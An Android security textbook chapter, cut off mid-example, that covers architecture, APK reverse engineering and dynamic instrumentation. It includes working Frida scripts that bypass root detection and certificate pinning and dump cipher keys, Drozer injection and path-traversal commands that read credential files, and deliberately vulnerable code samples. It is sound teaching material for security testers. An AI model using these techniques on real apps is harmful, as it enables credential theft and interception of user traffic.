# Chapter 14: Android Security — From Architecture to Exploitation

Android runs on over 3 billion devices worldwide. It powers your phone, your smart TV, your car's infotainment system, and even industrial control panels. That ubiquity makes it one of the most important security targets on the planet. This chapter takes you from the ground up — starting with how Android is built, moving through how attackers break it, and landing on real-world exploitation techniques used by nation-state actors and everyday criminals alike. You don't need to be a developer to follow along, but by the end, you'll think like one — and like an attacker.

---

## 1. Android Architecture & Security Model

### Understanding Android from the Ground Up

Before you can attack or defend Android, you need to understand what Android actually is. Most people think of Android as "the thing that runs apps on my phone." That's true, but it's like describing a house as "the thing you live in" — technically accurate, completely useless for understanding how to build or break one.

Android is a layered operating system. Think of it like a multi-story building where each floor depends on the one below it. The basement is Linux. The ground floor is Android's own kernel patches and hardware drivers. The middle floors are Android's runtime and system services. The top floor is where your apps live. Each floor has security controls, and an attacker who compromises a lower floor can potentially own everything above it.

```
+--------------------------------------------------+
|                  USER APPS                        |
|  Gmail, Chrome, Banking App, Games, etc.          |
+--------------------------------------------------+
|              APPLICATION FRAMEWORK                |
|  Activity Manager, Package Manager, WindowMgr     |
|  Content Providers, Notification Manager          |
+--------------------------------------------------+
|          ANDROID RUNTIME (ART)                    |
|  DEX bytecode execution, JIT/AOT compilation      |
|  Core Java libraries                              |
+--------------------------------------------------+
|           NATIVE LIBRARIES (C/C++)                |
|  OpenSSL/BoringSSL, SQLite, WebKit, Bionic libc  |
+--------------------------------------------------+
|     HARDWARE ABSTRACTION LAYER (HAL)              |
|  Camera HAL, Bluetooth HAL, Sensor HAL            |
+--------------------------------------------------+
|              LINUX KERNEL                         |
|  + Android-specific patches:                     |
|    Binder IPC, Ashmem, Wakelocks, ION allocator  |
|    Low Memory Killer, Logger                      |
+--------------------------------------------------+
|           HARDWARE (SoC, TEE, SE)                 |
|  ARM TrustZone, StrongBox, Secure Element        |
+--------------------------------------------------+
```

### The Linux Kernel Foundation

Android is built on top of the Linux kernel, but it is not just regular Linux with a different UI slapped on top. Google maintains an Android-specific fork of the Linux kernel with dozens of custom patches that make it suitable for mobile devices with limited battery, RAM, and processing power, while also adding security features that standard Linux does not have.

The Linux kernel gives Android several foundational security properties:

**Process isolation**: Every process runs in its own memory space. Process A cannot read or write Process B's memory. This is enforced by the CPU's memory management unit (MMU). If one app crashes or gets compromised, it theoretically cannot touch other apps.

**User/group permissions**: Linux has a concept of users and groups, and processes run as specific users. Android repurposes this elegantly — each installed app gets its own unique Linux user ID (UID). App with UID 10052 cannot access files owned by UID 10053. It is like giving every tenant in an apartment building their own key that only opens their door.

**File system permissions**: Files have read/write/execute permissions per user. System files are owned by system users that apps cannot impersonate.

**Android-Specific Kernel Patches**:

- **Binder IPC**: The primary way apps communicate with each other and with system services.
- **Ashmem (Anonymous Shared Memory)**: Allows processes to share memory regions safely.
- **ION Memory Allocator**: Manages memory for GPU, camera, and other hardware. Has historically been a rich source of kernel vulnerabilities.
- **Wakelocks**: Allow apps to prevent the CPU from sleeping when they need to complete work.
- **Low Memory Killer (LMK)**: When RAM gets low, Android kills background processes.
- **Logger**: Android's kernel logging system (feeds logcat). Apps used to be able to read all system logs, which leaked sensitive info. Android 4.1 restricted this so apps can only read their own logs.

### Binder IPC — The Nervous System of Android

IPC stands for Inter-Process Communication. On a desktop Linux system, processes might communicate via sockets, pipes, or shared files. Android has its own custom mechanism called Binder, and it is fundamental to how Android works.

Here is why Android needed a custom IPC mechanism: Android apps frequently need to call into system services. Your banking app needs to make a network request, vibrate the phone, access GPS. In standard Linux, each of these would require multiple round trips and complex privilege management. Binder makes this fast, secure, and simple.

```
APP PROCESS                    SYSTEM SERVER PROCESS
+----------+                   +------------------+
|  Banking  |                  | Location Service |
|   App     |   Binder call    | (runs as system) |
|           |----------------->|                  |
|           |<-----------------| Returns location |
+----------+   Binder reply    +------------------+
      |                               |
      +----------+  +----------------+
                 |  |
           +-----v--v------+
           |  BINDER DRIVER |
           |  (kernel space)|
           |                |
           | - Authenticates|
           |   caller UID   |
           | - Marshals data|
           | - Enforces perms|
           +----------------+
```

The brilliant part of Binder is that the kernel driver sits in the middle. When your app calls a system service through Binder, the kernel driver automatically attaches your app's UID and PID to the transaction. The system service can then check "who is calling me?" and decide whether to allow it. This is how Android's permission system actually works at the kernel level.

From a security perspective, Binder provides:
- **Caller authentication**: The kernel sets the caller's UID/PID, which cannot be spoofed by userspace
- **Object references**: You can pass handles to Binder objects across processes
- **Synchronous RPC**: Binder calls block the caller until the callee responds
- **Death notifications**: A process can be notified when a Binder service it is using dies

Binder vulnerabilities have historically been very serious. CVE-2019-2215 (also known as "Bad Binder") was a use-after-free vulnerability in the Binder driver itself that allowed local privilege escalation to kernel level, reportedly used in the wild by NSO Group.

### Android Permission Model

When you install an app and it asks "Can this app access your location?" that is the Android permission system at work. Android permissions are divided into several categories:

**Normal Permissions**: Automatically granted at install time without asking the user. Low risk to user privacy. Examples: INTERNET, VIBRATE, SET_ALARM.

**Dangerous Permissions**: Require explicit user approval. Could give the app access to sensitive data. Examples: READ_CONTACTS, ACCESS_FINE_LOCATION, CAMERA, RECORD_AUDIO, READ_SMS. Starting in Android 6.0 (Marshmallow), these must be requested at runtime when the feature is first used. Users are more likely to deny a permission when they understand the context.

**Signature Permissions**: Only granted to apps signed with the same certificate as the app that defined the permission.

**Signature|privileged Permissions**: Must be both signed with the platform certificate AND installed in the /system/priv-app/ directory.

```
PERMISSION GRANT FLOW:

App declares permission in AndroidManifest.xml
              |
              v
Is it a NORMAL permission?
    YES --> Auto-granted at install
    NO  --> Is it DANGEROUS?
              YES --> Runtime dialog shown to user
                        User ALLOWS --> Granted
                        User DENIES --> Not granted (app must handle)
              NO  --> Is it SIGNATURE?
                        Matching cert? --> Auto-granted
                        Wrong cert?   --> Never granted
```

**Attacker Perspective**: Permissions are not always enforced correctly. Custom permissions defined by third-party apps may have the wrong protection level. An app might define a permission as android:protectionLevel="normal" when it should be "signature", allowing any app to request and receive it. This is a real vulnerability class called "permission squatting" or "confused deputy" attacks.

### Application Sandbox

Every installed Android app gets a unique Linux user ID (UID) assigned at install time. This UID never changes as long as the app is installed. When the app runs, its process runs under that UID.

```
FILE SYSTEM VIEW:
/data/data/com.bankingapp/     (owned by UID 10052)
    shared_prefs/
        credentials.xml        (rw-rw---- 10052:10052)
    databases/
        transactions.db        (rw-rw---- 10052:10052)
    
/data/data/com.malwareapp/     (owned by UID 10099)
    -- CANNOT ACCESS banking app files --
    -- Reads return "Permission denied" --
```

This sandbox applies to:
- **File system**: Each app has its own private directory in /data/data/package.name/
- **Memory**: Process memory is isolated at the MMU level
- **IPC**: Apps can only communicate via explicit, documented channels
- **Network**: All apps share the network stack, but permission is required

**Sandbox Escapes**: The sandbox is not perfect. Historical escape routes include:
- Kernel vulnerabilities (attacking the Linux kernel directly bypasses all Android security)
- Vulnerabilities in system services running outside the sandbox
- Side-channel attacks (timing, cache behavior, power consumption)
- Shared resources (clipboard, certain system calls observable from any app)

### SELinux on Android

Standard Linux permissions are "discretionary" — meaning the file owner decides who gets access. SELinux (Security-Enhanced Linux) adds "mandatory access control" — even if you own a file, the SELinux policy can prevent you from accessing it if your process type does not have permission.

Android has used SELinux in enforcing mode since Android 5.0 (Lollipop).

How SELinux works:
- Every process has a **type** (domain): untrusted_app, system_app, mediaserver, installd
- Every file, socket, and resource has a **label**: app_data_file, system_file
- The SELinux policy is a set of rules: "process type X is allowed to do action Y on resource with label Z"
- Example rule: allow untrusted_app app_data_file:file { read write create }

```
SELinux DECISION FLOW:

Process (untrusted_app) tries to open /data/data/com.bank/databases/
                    |
                    v
          What label does the file have?
          --> app_data_file (of another app)
                    |
                    v
          Is there a policy rule allowing
          untrusted_app to read app_data_file 
          of a DIFFERENT app? --> NO
                    |
                    v
              ACCESS DENIED
              (audit log written)
```

When you root an Android phone by exploiting a vulnerability, one of the first things exploits do is set SELinux to permissive mode: setenforce 0. This disables the mandatory access controls.

### Verified Boot

Android Verified Boot (AVB) ensures that every piece of software that executes during boot has been verified against a known-good cryptographic signature, starting from the hardware root of trust.

**dm-verity**: The Linux kernel feature that verifies the integrity of block devices at read time. The system partition has a cryptographic hash tree computed over its entire contents. If anything has been modified, the hash will not match and the boot fails.

```
BOOT CHAIN OF TRUST:

Hardware Root of Trust (burned into SoC)
        |
        | Verifies signature of
        v
Bootloader (BL1/BL2/BL31)
        |
        | Verifies signature of
        v
Boot Image (kernel + ramdisk)
        |
        | dm-verity verifies
        v
System Partition (read-only OS files)
        |
        | Package Manager verifies
        v
Installed Apps (verified against stored cert)
```

**What Verified Boot prevents**:
- Persistent rootkits that modify system files (detected on next boot)
- Bootkit malware (bootloader modifications fail signature verification)
- Rollback attacks (AVB2 includes rollback protection using a counter in secure storage)

**What Verified Boot does NOT prevent**:
- Runtime exploitation (malware that runs in memory without modifying files)
- Vulnerabilities in verified code (the signature only proves the code is what the vendor shipped)
- Unlocked bootloaders (on developer devices, users can unlock the bootloader which disables AVB)

### TEE — The Vault Inside Your Phone

The Trusted Execution Environment (TEE) is a secure, isolated processor environment that exists alongside the main Android OS. Even if the Android OS is fully compromised, the TEE remains secure (in theory).

Android uses ARM TrustZone to implement the TEE. TrustZone creates two "worlds": the Normal World (where Android runs) and the Secure World (where the TEE runs). The switch between worlds is controlled by hardware that cannot be bypassed by software.

```
ARM TRUSTZONE:

NORMAL WORLD                  SECURE WORLD
+------------------+          +------------------+
| Android OS       |          | TEE OS           |
| (Linux kernel)   |          | (e.g., OPTEE,    |
| All apps         |          |  Qualcomm QTEE,  |
|                  |  Monitor | Samsung Kinibi)  |
|                  |  Mode    |                  |
| Cannot access    |<-------->| - Key storage    |
| secure memory    |  SMC     | - Biometric auth |
| or registers     |          | - DRM processing |
+------------------+          | - Crypto ops     |
                               +------------------+
                               
SMC = Secure Monitor Call (hardware-enforced transition)
```

**What the TEE does on Android**:

1. **Key Storage**: Private keys for certificates, attestation, DRM never leave the TEE.
2. **Biometric Authentication**: Fingerprint and face recognition templates are stored in the TEE. The main OS never sees the raw biometric data.
3. **DRM**: Netflix Widevine L1 certification means video decryption happens inside the TEE.
4. **Android Keystore**: The API that apps use to store cryptographic keys. With hardware-backed keystore, keys are stored in the TEE.

**StrongBox**: Introduced in Android 9, StrongBox is a physically separate secure processor with dedicated flash storage, a true random number generator, and resistance to physical tampering. Pixel phones use a Titan M chip as StrongBox.

**Hardware-Backed Keystore vs Software Keystore**:
- Software keystore: Keys are encrypted and stored in /data/misc/keystore/ by the keystore daemon. If the OS is compromised, an attacker with root access could potentially extract these keys.
- Hardware-backed keystore: Keys are generated inside the TEE and never leave. Even root on the Android OS cannot extract the key material.

**TEE Vulnerabilities**: The TEE is not invincible. TEE OS code has had serious vulnerabilities:
- CVE-2015-6639: Qualcomm TrustZone privilege escalation
- Samsung Kinibi TEE vulnerabilities allowed extracting fingerprint data

---

## 2. APK Internals & Reverse Engineering

### What Is an APK, Really?

An APK (Android Package) file is just a ZIP archive with a specific structure. If you rename any .apk file to .zip and open it, you will see everything inside.

```
APK STRUCTURE:
myapp.apk (ZIP archive)
├── AndroidManifest.xml      (binary XML - app identity, permissions, components)
├── classes.dex              (compiled Java/Kotlin code in DEX format)
├── classes2.dex             (if app is large, multiple DEX files)
├── classes3.dex             
├── resources.arsc           (compiled resource table)
├── res/                     (resource files)
│   ├── layout/              (XML layout files - binary format)
│   ├── drawable/            (images)
│   └── values/              (strings, colors - binary XML)
├── assets/                  (raw files accessible via AssetManager)
│   ├── config.json          (configuration - often has API endpoints)
│   ├── certificates/        (sometimes TLS certificates for pinning)
│   └── databases/           (sometimes pre-populated SQLite databases)
├── lib/                     (native libraries)
│   ├── armeabi-v7a/         (32-bit ARM)
│   ├── arm64-v8a/           (64-bit ARM - most modern phones)
│   ├── x86/                 (32-bit Intel - emulators)
│   └── x86_64/              (64-bit Intel - emulators)
├── META-INF/                (signature files)
│   ├── MANIFEST.MF          (hash of every file in APK)
│   ├── CERT.SF              (signed version of MANIFEST.MF)
│   └── CERT.RSA             (developer certificate + signature)
└── kotlin/                  (Kotlin metadata, if Kotlin app)
```

### DEX Bytecode — The Language Android Actually Runs

When a Java or Kotlin developer writes Android code, it goes through a multi-step compilation process:

```
APK COMPILATION PIPELINE:

Java/Kotlin source (.java/.kt)
        |
        | javac / kotlinc
        v
JVM bytecode (.class files)
        |
        | D8 / R8 compiler (formerly dx)
        v
DEX bytecode (.dex files)
        |
        | ART (Android Runtime)
        v
Native machine code (at install time via dex2oat)
```

DEX (Dalvik Executable) format is designed for mobile constraints. It is more compact than JVM bytecode, uses fewer instructions, and shares the constant pool across all classes in the file.

**Dalvik vs ART**:
- **Dalvik**: The original Android runtime (Android 1.0 to 4.3). Interpreted DEX bytecode at runtime. Slow but low storage.
- **ART (Android Runtime)**: Replaced Dalvik in Android 5.0. Compiles DEX to native code either at install time (AOT) or at runtime (JIT). Much faster. Modern Android uses a hybrid approach.

From a security perspective, DEX bytecode is easier to reverse engineer than native code. DEX instructions are high-level enough that decompilers can produce near-original Java source code.

### APK Decompilation Workflow

```
COMPLETE STATIC ANALYSIS WORKFLOW:

target.apk
    |
    +---> apktool d target.apk
    |         |
    |         +-> AndroidManifest.xml (exported components, permissions)
    |         +-> smali/ (low-level code)
    |         +-> assets/ (config files, certs)
    |
    +---> jadx-gui target.apk
    |         |
    |         +-> Java source (search for secrets, logic, vuln patterns)
    |         +-> Search: "http://", hardcoded values, crypto misuse
    |
    +---> strings classes.dex
    |         +-> Raw strings (URLs, keys, messages)
    |
    +---> unzip -d extracted target.apk
              +-> lib/ (native .so files - reverse with Ghidra/IDA)
              +-> META-INF/ (developer certificate)
              +-> assets/ (raw files unchanged)
```

### Static Analysis with apktool

apktool is the standard tool for decompiling and recompiling Android APKs. It decodes the binary formats back to human-readable forms.

```bash
# Install apktool (cross-platform, requires Java)
# Available on Kali and BlackArch
sudo apt install apktool    # Kali
sudo pacman -S apktool      # BlackArch

# Decompile an APK
apktool d target.apk -o output_dir

# This produces:
# output_dir/
#   AndroidManifest.xml    (human-readable XML)
#   smali/                 (Smali assembly code)
#   res/                   (decoded resources)
#   assets/                (raw assets, unchanged)

# Recompile after modification
apktool b output_dir -o modified.apk

# Sign the recompiled APK (required to install)
java -jar uber-apk-signer.jar --apks modified.apk
```

**Why recompile?**: Security researchers and attackers often modify APKs to:
- Disable root detection checks
- Bypass certificate pinning
- Add logging to understand app behavior
- Inject backdoors into legitimate apps for testing

### JADX — Java Decompilation from DEX

While apktool gives you Smali (assembly), JADX takes DEX bytecode and produces Java source code — much more readable.

```bash
# Install JADX
sudo apt install jadx    # Kali

# Decompile APK to Java
jadx -d output_dir target.apk

# GUI mode (much more useful for browsing)
jadx-gui target.apk
```

**What to look for in JADX output**:

```java
// Example: Finding hardcoded API keys
String API_KEY = "sk-1234567890abcdef";
String SECRET = "your_secret_here";
String BASE_URL = "https://internal-api.company.com";

// Example: Finding certificate pinning implementation
OkHttpClient client = new OkHttpClient.Builder()
    .certificatePinner(new CertificatePinner.Builder()
        .add("api.example.com", "sha256/AAAAAAAAAAAAAAAAAAAAAAAAA=")
        .build())
    .build();

// Example: Finding SQL queries (potential injection)
db.rawQuery("SELECT * FROM users WHERE name = '" + userInput + "'", null);
```

### Reading AndroidManifest.xml for Attack Surface

The AndroidManifest.xml is the most important file for understanding an app's security posture.

```xml
<!-- DANGEROUS: exported activity with no permission check -->
<activity android:name=".AdminActivity"
          android:exported="true">
</activity>

<!-- DANGEROUS: exported content provider -->
<provider android:name=".DataProvider"
          android:authorities="com.example.provider"
          android:exported="true"
          android:grantUriPermissions="true" />

<!-- DANGEROUS: exported broadcast receiver -->
<receiver android:name=".CommandReceiver"
          android:exported="true">
    <intent-filter>
        <action android:name="com.example.EXECUTE_COMMAND" />
    </intent-filter>
</receiver>

<!-- CONCERNING: debuggable in release build -->
<application android:debuggable="true"
             android:allowBackup="true">
```

**android:debuggable="true"**: This is a critical misconfiguration. A debuggable app allows:
- Attaching a debugger (adb jdwp / jdb)
- Running arbitrary code in the app's context without root
- Bypassing many security controls

### Smali — Assembly Language of Android

When apktool decompiles DEX bytecode, it produces Smali. Smali is a human-readable representation of DEX bytecode.

```smali
# Example: Smali code to bypass root detection
# Original code (in Java): return RootDetector.isRooted();

.method public static isRooted()Z  # Z = boolean return type
    .registers 2
    
    invoke-static {}, Lcom/security/RootCheck;->checkSu()Z
    move-result v0
    
    if-eqz v0, :not_rooted
    
    const/4 v0, 0x1      # return true (is rooted)
    return v0
    
    :not_rooted
    const/4 v0, 0x0      # return false (not rooted)  
    return v0
.end method

# BYPASS: Change to always return false (0x0)
.method public static isRooted()Z
    .registers 1
    const/4 v0, 0x0      # Always return false
    return v0
.end method
```

### ProGuard/R8 Obfuscation and How to Defeat It

ProGuard (and its replacement R8) is the obfuscation tool used in most production Android apps. It does three things:
1. **Shrinking**: Removes unused code and resources
2. **Optimization**: Makes code run faster
3. **Obfuscation**: Renames classes, methods, and fields to meaningless names

```java
// BEFORE obfuscation:
public class UserLoginManager {
    public boolean validatePassword(String password) {
        return password.equals(getStoredHash());
    }
}

// AFTER ProGuard obfuscation:
public class a {
    public boolean a(String a) {
        return a.equals(b());
    }
}
```

Strategies to defeat obfuscation:

**1. String search**: Hardcoded strings are rarely obfuscated.

```bash
# Find strings in APK
strings classes.dex | grep -E "https?://"
strings classes.dex | grep -i "api_key\|secret\|password\|token"
```

**2. Behavior-based identification**: Functions doing important things use system APIs that cannot be renamed. Search for calls to HttpURLConnection, Cipher, MessageDigest.

**3. Dynamic analysis**: Run the app and observe its behavior. Frida can hook renamed methods by their current obfuscated name.

**4. Mapping files**: During development, ProGuard generates a mapping.txt file that maps obfuscated names back to original names. If this file leaks, you can de-obfuscate the entire app.

### Identifying Hardcoded Secrets

One of the most common and embarrassing vulnerabilities in Android apps is hardcoded secrets.

```bash
# Static scan with grep after JADX decompilation
grep -r "api_key" output_dir/sources/
grep -r "private_key" output_dir/sources/
grep -r "password" output_dir/sources/
grep -r "secret" output_dir/sources/

# Regex patterns for common secret formats
grep -rE "sk-[a-zA-Z0-9]{40,}" output_dir/     # OpenAI API keys
grep -rE "AKIA[A-Z0-9]{16}" output_dir/          # AWS Access Keys

# Check assets directory
cat output_dir/assets/config.json
cat output_dir/assets/google-services.json   # Contains Firebase API key

# Check resources
grep -r "maps_api_key" output_dir/res/values/
```

**Real-world impact of hardcoded secrets**:
- AWS API keys in APKs have led to millions of dollars in unauthorized cloud bills
- Firebase API keys in APKs allow accessing databases if Firebase Security Rules are misconfigured
- Internal API endpoints in APKs expose backend services to direct attack

---

## 3. Dynamic Analysis & Instrumentation

### Frida — The Swiss Army Knife of Mobile Instrumentation

If apktool and JADX are about understanding code at rest, Frida is about understanding code in motion. Frida is a dynamic instrumentation framework that lets you inject JavaScript into running processes to observe and modify their behavior in real time.

Frida works by injecting a native library into a running process. This library hosts a JavaScript engine (V8) and exposes APIs for intercepting function calls, reading and writing memory, calling functions yourself, and replacing function implementations.

```
FRIDA ARCHITECTURE:

Your Machine (attacker/tester)
+------------------+
| frida CLI / REPL |
| Python script    |
|                  |
| frida -U -f com.target.app -l script.js
+--------+---------+
         | USB / Network (ADB tunnel)
         v
Android Device
+------------------+
| frida-server     |
| (running as root |
|  on device)      |
+--------+---------+
         | ptrace / memory injection
         v
+------------------+
| Target App       |
| Process          |
|                  |
| [frida gadget.so]| <-- injected
|   V8 JavaScript  |
|   engine         |
|   watching all   |
|   function calls |
+------------------+
```

**Setup**:

```bash
# On your machine - install frida
pip3 install frida-tools

# Download frida-server for your device's architecture
# Check device arch: adb shell getprop ro.product.cpu.abi
# Download from: https://github.com/frida/frida/releases

# Push to device and start
adb push frida-server /data/local/tmp/
adb shell chmod 755 /data/local/tmp/frida-server
adb shell /data/local/tmp/frida-server &

# Verify it works
frida-ps -U    # List running processes on USB device
```

**Hooking Java methods at runtime**:

```javascript
// script.js - Hook any Java method
Java.perform(function() {
    var MainActivity = Java.use("com.example.app.MainActivity");
    
    // Hook the login method
    MainActivity.login.implementation = function(username, password) {
        console.log("[*] login() called");
        console.log("[*] Username: " + username);
        console.log("[*] Password: " + password);
        
        var result = this.login(username, password);
        console.log("[*] login() returned: " + result);
        
        return result;   // Return original result
        // OR: return true;  // Always succeed (bypass auth)
    };
});
```

```bash
# Run the script
frida -U -f com.example.app -l script.js --no-pause
```

**Bypassing root detection with Frida**:

```javascript
// Bypass common root detection patterns
Java.perform(function() {
    
    // 1. Bypass File.exists() checks for su binary
    var File = Java.use("java.io.File");
    File.exists.implementation = function() {
        var path = this.getAbsolutePath();
        if (path.indexOf("su") !== -1 || 
            path.indexOf("magisk") !== -1 ||
            path.indexOf("busybox") !== -1) {
            console.log("[Frida] Blocked file check: " + path);
            return false;
        }
        return this.exists();
    };
    
    // 2. Bypass RootBeer library (common root detection library)
    try {
        var RootBeer = Java.use("com.scottyab.rootbeer.RootBeer");
        RootBeer.isRooted.implementation = function() {
            console.log("[Frida] RootBeer.isRooted() bypassed");
            return false;
        };
    } catch(e) { }
    
    // 3. Bypass Runtime.exec() checks (trying to run su)
    var Runtime = Java.use("java.lang.Runtime");
    Runtime.exec.overload('java.lang.String').implementation = function(cmd) {
        if (cmd.indexOf("su") !== -1 || cmd.indexOf("which") !== -1) {
            console.log("[Frida] Blocked exec: " + cmd);
            return this.exec("echo not_root");
        }
        return this.exec(cmd);
    };
});
```

**Bypassing certificate pinning with Frida**:

```javascript
// Universal certificate pinning bypass
Java.perform(function() {
    
    // Bypass OkHttp CertificatePinner
    try {
        var CertificatePinner = Java.use("okhttp3.CertificatePinner");
        CertificatePinner.check.overload('java.lang.String', 'java.util.List')
            .implementation = function(hostname, peerCertificates) {
                console.log("[Frida] CertificatePinner.check() bypassed for: " + hostname);
                return;
            };
    } catch(e) { console.log("OkHttp3 not found"); }
    
    // Bypass TrustManager
    var TrustManagerImpl = Java.use("com.android.org.conscrypt.TrustManagerImpl");
    TrustManagerImpl.verifyChain.implementation = function(
            untrustedChain, trustAnchorChain, host, clientAuth, ocspData, tlsSctData) {
        console.log("[Frida] TrustManagerImpl.verifyChain() bypassed for: " + host);
        return untrustedChain;
    };
    
    // Bypass Network Security Config pinning
    var NetworkSecurityTrustManager = Java.use(
        "android.security.net.config.NetworkSecurityTrustManager");
    NetworkSecurityTrustManager.checkPins.implementation = function(chain) {
        console.log("[Frida] NetworkSecurityTrustManager.checkPins() bypassed");
        return;
    };
});
```

**Dumping encryption keys**:

```javascript
// Hook Cipher to dump encryption keys as they are used
Java.perform(function() {
    var Cipher = Java.use("javax.crypto.Cipher");
    
    Cipher.init.overload('int', 'java.security.Key').implementation = function(mode, key) {
        var modeStr = mode === 1 ? "ENCRYPT" : "DECRYPT";
        console.log("[Frida] Cipher.init() - Mode: " + modeStr);
        
        var keyBytes = key.getEncoded();
        if (keyBytes !== null) {
            var hex = "";
            for (var i = 0; i < keyBytes.length; i++) {
                hex += ("0" + (keyBytes[i] & 0xFF).toString(16)).slice(-2);
            }
            console.log("[Frida] Key: " + hex);
        }
        
        return this.init(mode, key);
    };
});
```

**Tracing all function calls**:

```bash
# frida-trace: automatically trace method calls matching a pattern
frida-trace -U -f com.example.app \
    -j "com.example.app.crypto.*"   # Trace all methods in crypto package

# Trace native function calls
frida-trace -U -f com.example.app \
    -i "SSL_*"    # Trace all SSL_ native functions
```

### objection — Frida-Based Mobile Security Toolkit

objection is built on top of Frida and provides a ready-made set of security testing commands without requiring you to write JavaScript.

```bash
# Install objection
pip3 install objection

# Launch against a running app
objection -g com.example.app explore

# Launch and instrument the app with SSL pinning bypass on start
objection -g com.example.app explore --startup-command \
    "android sslpinning disable"
```

**Key objection commands**:

```
# SSL pinning bypass with a single command
android sslpinning disable

# Root detection bypass
android root disable

# List activities (components)
android hooking list activities

# Start a specific activity directly (test exported components)
android intent launch_activity com.example.app.AdminActivity

# File system exploration
env    # Show app directories
file download /data/data/com.example.app/shared_prefs/credentials.xml

# Memory search
memory search --string "password"
memory dump all mem_dump.bin

# List loaded classes
android hooking list classes

# Hook all methods of a class
android hooking watch class com.example.app.AuthManager

# Hook a specific method with arguments
android hooking watch class_method com.example.app.AuthManager.login \
    --dump-args --dump-return
```

**Real workflow with objection**:

```bash
# 1. Start frida-server on device
# 2. Open objection against target app
objection -g com.bankingapp.android explore

# 3. Inside objection REPL:
android sslpinning disable

# 4. Configure Burp Suite as proxy on device
# All HTTPS traffic now flows through Burp, decrypted

# 5. Explore file system
ls /data/data/com.bankingapp.android/
cat /data/data/com.bankingapp.android/shared_prefs/UserPrefs.xml

# 6. Search memory for credentials
memory search --string "Bearer "
```

### MobSF — Mobile Security Framework

MobSF is an automated all-in-one mobile security testing framework.

```bash
# Run MobSF with Docker (easiest method, cross-platform)
docker pull opensecurity/mobile-security-framework-mobsf:latest
docker run -it --rm -p 8000:8000 opensecurity/mobile-security-framework-mobsf:latest

# Access web UI at http://localhost:8000
# Upload APK and get automated analysis
```

**What MobSF static analysis checks**:
- Exported components with no permissions
- Cleartext traffic allowance in Network Security Config
- Hardcoded secrets via regex patterns
- Insecure cryptographic usage (ECB mode, MD5 for passwords)
- WebView misconfigurations
- Manifest permission analysis
- Certificate information

**MobSF dynamic analysis** (requires Android emulator):
- Automated app launching and interaction
- Network traffic capture
- API call logging
- File system changes monitoring
- Sensitive data in logs

### Drozer — Android Attack Framework

Drozer is designed specifically for exploiting Android's inter-component communication.

```bash
# Drozer requires an Android agent installed on device/emulator
# Available on Kali: sudo apt install drozer

# Start drozer server
adb forward tcp:31415 tcp:31415
drozer console connect
```

**Drozer attack commands**:

```bash
# Find attack surface for a package
run app.package.attacksurface com.example.vulnerable

# Expected output:
# 3 activities exported
# 1 broadcast receivers exported
# 2 content providers exported
# 0 services exported

# List exported activities
run app.activity.info -a com.example.vulnerable

# Start an exported activity
run app.activity.start --component com.example.vulnerable \
    com.example.vulnerable.AdminActivity

# Enumerate content providers
run app.provider.info -a com.example.vulnerable

# Query a content provider (potential data extraction)
run app.provider.query content://com.example.vulnerable.provider/users

# SQL injection in content provider
run app.provider.query content://com.example.vulnerable.provider/users \
    --projection "* FROM users--"

# Find content providers with file paths (path traversal)
run app.provider.finduri com.example.vulnerable

# Read files via content provider path traversal
run app.provider.read content://com.example.vulnerable.provider/../../../data/data/com.example.vulnerable/shared_prefs/credentials.xml

# Test broadcast receivers
run app.broadcast.send --action com.example.RESET_PASSWORD \
    --extra string email "victim@example.com"
```

---

## 4. Common Android Vulnerabilities

### Insecure Data Storage

Android apps have multiple ways to store data locally, and each has its own set of security pitfalls.

**SharedPreferences** stores data in XML files at /data/data/package.name/shared_prefs/. On a rooted device or via ADB on a debuggable app, these are trivially accessible.

```java
// VULNERABLE: Storing sensitive data in SharedPreferences
SharedPreferences prefs = getSharedPreferences("UserData", MODE_PRIVATE);
SharedPreferences.Editor editor = prefs.edit();
editor.putString("auth_token", "Bearer eyJhbGci...");  // PLAINTEXT TOKEN
editor.putString("password", userPassword);              // PLAINTEXT PASSWORD
editor.commit();

// Resulting file at shared_prefs/UserData.xml:
// <?xml version='1.0' encoding='utf-8' standalone='yes' ?>
// <map>
//     <string name="auth_token">Bearer eyJhbGci...</string>
//     <string name="password">hunter2</string>
// </map>

// SECURE: Use EncryptedSharedPreferences (Jetpack Security)
MasterKey masterKey = new MasterKey.Builder(context)
    .setKeyScheme(MasterKey.KeyScheme.AES256_GCM)
    .build();

SharedPreferences encryptedPrefs = EncryptedSharedPreferences.create(
    context,
    "secret_shared_prefs",
    masterKey,
    EncryptedSharedPreferences.PrefKeyEncryptionScheme.AES256_SIV,
    EncryptedSharedPreferences.PrefValueEncryptionScheme.AES256_GCM
);
```

**SQLite databases** are used for structured data storage. Located at /data/data/package.name/databases/. Common issues:

```java
// VULNERABLE: Storing sensitive data unencrypted in SQLite
db.execSQL("CREATE TABLE users (id INTEGER, username TEXT, password TEXT, " +
           "auth_token TEXT, credit_card TEXT)");

// SECURE: Use SQLCipher for encrypted SQLite
import net.zetetic.database.sqlcipher.SQLiteDatabase;
SQLiteDatabase.loadLibs(context);
SQLiteDatabase db = SQLiteDatabase.openOrCreateDatabase(
    databaseFile, "encryption_passphrase", null, null);
```

**External Storage** is the most dangerous storage location — the sdcard. Any app with READ_EXTERNAL_STORAGE permission can read files there.

```java
// VULNERABLE: Saving sensitive data to external storage
File file = new File(Environment.getExternalStorageDirectory(), 
                     "myapp/credentials.txt");
// Now ANY app with READ_EXTERNAL_STORAGE can read this

// SECURE: Use internal storage
File file = new File(context.getFilesDir(), "credentials.txt");
// Only your app can read this (without root)
```

**Log files** are a common source of sensitive data exposure:

```java
// VULNERABLE: Logging sensitive data
Log.d("AUTH", "Login successful, token: " + authToken);
Log.d("PAYMENT", "Processing card: " + creditCardNumber);

// Check for sensitive log output:
// adb logcat | grep -i "token\|password\|card\|secret"

// SECURE: Remove sensitive logging before release
if (BuildConfig.DEBUG) {
    Log.d("AUTH", "Token: " + authToken);
}
```

### Insecure Communication

**HTTP instead of HTTPS**:

```xml
<!-- VULNERABLE: Allow cleartext HTTP -->
<network-security-config>
    <base-config cleartextTrafficPermitted="true" />
</network-security-config>

<!-- SECURE: Block cleartext entirely -->
<network-security-config>
    <base-config cleartextTrafficPermitted="false">
        <trust-anchors>
            <certificates src="system" />
        </trust-anchors>
    </base-config>
</network-security-config>
```

**Trusting all certificates**:

```java
// VULNERABLE: Trust ALL certificates - equivalent to using HTTP
TrustManager[] trustAllCerts = new TrustManager[] {
    new X509TrustManager() {
        public X509Certificate[] getAcceptedIssuers() { return null; }
        public void checkClientTrusted(X509Certificate[] certs, String authType) {}
        public void checkServerTrusted(X509Certificate[] certs, String authType) {}
    }
};

SSLContext sc = SSLContext.getInstance("SSL");
